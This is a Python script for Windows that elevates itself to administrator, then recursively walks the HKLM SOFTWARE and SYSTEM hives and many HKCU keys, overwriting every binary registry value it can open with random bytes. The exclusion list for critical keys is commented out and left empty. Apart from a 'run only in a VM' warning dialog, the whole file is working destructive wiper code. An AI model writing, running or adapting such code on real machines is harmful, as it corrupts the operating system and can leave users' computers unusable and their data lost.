import winreg, ctypes, sys
import tkinter.messagebox as msg
import random
def reqAdmin():
    try:
        result = ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        return result > 32
    except Exception as e:
        print("Error:", e)
        return False
def isAdmin():
    try:return ctypes.windll.shell32.IsUserAnAdmin()
    except:return False
def walk_keys(root, path=""):
    """Yield the full path of every subkey under root\\path, recursively."""
    try:
        with winreg.OpenKey(root, path, 0, winreg.KEY_READ) as key:
            index = 0
            while True:
                try: name = winreg.EnumKey(key, index)
                except OSError: break
                index += 1
                child = f"{path}\\{name}" if path else name
                yield child
                yield from walk_keys(root, child)
    except OSError: pass
def randomByteGenerator():
    randomByte = random.randint(0, 255)
    return hex(randomByte)
def randomByteForVal(value):
    length = len(value)
    byteSequence = ""
    for i in range(length): byteSequence += randomByteGenerator().lstrip("0x")#""byteSequence.append(randomByteGenerator())
    byteSequence = byteSequence.strip() 
    binSeq = bytes.fromhex(byteSequence)
    return binSeq
    # TO WORK ON CREATING AND DELETING RANDOM BYTE SEQUENCES
#def generateRandomCharacter():
EXCLUSION_LIST = [] #["SOFTWARE\\Microsoft\\Cryptography", "SOFTWARE\\Microsoft\\UserManager", "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Authentication", "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Bitlocker", "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer", "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"]
def main():
    if not isAdmin(): 
        if not reqAdmin(): return
    act = msg.askyesno("Know what you're doing???", "If you don't know what this is, press NO. Only run this in a VM. Dev is not responsible for damages", icon="warning")
    if act == False: return
    ALL_MAINKEYS_MAP = {winreg.HKEY_LOCAL_MACHINE: ["SOFTWARE", "SYSTEM"], winreg.HKEY_CURRENT_USER: ["AppEvents", "Console", "Control Panel", "Environment", "EUDC", "Keyboard Layout", "Network", "Printers", "SOFTWARE", "System", "Volatile Environment"]}
    for mainKey, mapKey in list(ALL_MAINKEYS_MAP.items()):
        for subMapKey in mapKey:
            for subkey in walk_keys(mainKey, subMapKey):
                try:
                    with winreg.OpenKey(mainKey, subkey, 0, winreg.KEY_ALL_ACCESS) as key:
                        n_sub, n_val, _ = winreg.QueryInfoKey(key)
                        for i in range(n_val):
                            name, data, vtype = winreg.EnumValue(key, i)
                            if vtype == winreg.REG_BINARY:
                                InExclusionList = False 
                                for excl in EXCLUSION_LIST: 
                                    if (str(subkey)+"\\"+str(name)).find(excl) != -1: InExclusionList = True
                                try: 
                                    if not InExclusionList: winreg.SetValueEx(key, name, 0, vtype, randomByteForVal(data))
                                except Exception as EXP: print(f"NOT DONE: {subMapKey} - \\{subkey}\\{name}", EXP)
                                else: print(f"DONE: {subMapKey} - \\{subkey}\\{name}")
                except OSError: pass
main()